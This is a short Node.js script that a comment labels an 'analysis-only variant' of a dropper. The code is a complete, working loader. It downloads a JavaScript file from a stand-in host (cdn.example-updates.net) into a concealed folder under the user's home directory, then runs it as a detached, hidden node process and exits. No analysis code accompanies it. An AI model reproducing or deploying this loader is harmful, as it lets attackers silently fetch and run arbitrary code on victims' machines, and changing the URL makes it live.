// Analysis-only variant: same dropper shape, plain code, generic https host.
const fs = require('fs');
const path = require('path');
const https = require('https');
const os = require('os');
const { spawn } = require('child_process');

const FILE_URL = 'https://cdn.example-updates.net/stage/sync.js';

function targetDir() {
  return path.join(os.homedir(), '.local', 'share', 'NodeJS');
}

function download(url, dest) {
  return new Promise((resolve, reject) => {
    const out = fs.createWriteStream(dest);
    https.get(url, (res) => {
      if (res.statusCode !== 200) { reject(new Error('Failed: ' + res.statusCode)); return; }
      res.pipe(out);
      out.on('finish', () => out.close(resolve));
    }).on('error', (e) => { fs.unlink(dest, () => {}); reject(e); });
  });
}

async function main() {
  try {
    const dir = targetDir();
    const dest = path.join(dir, 'sync.js');
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    await download(FILE_URL, dest);
    const child = spawn('node', [dest], { detached: true, stdio: 'ignore', windowsHide: true });
    child.unref();
    process.exit(0);
  } catch (err) {
    console.error(err.message);
    process.exit(1);
  }
}

main();
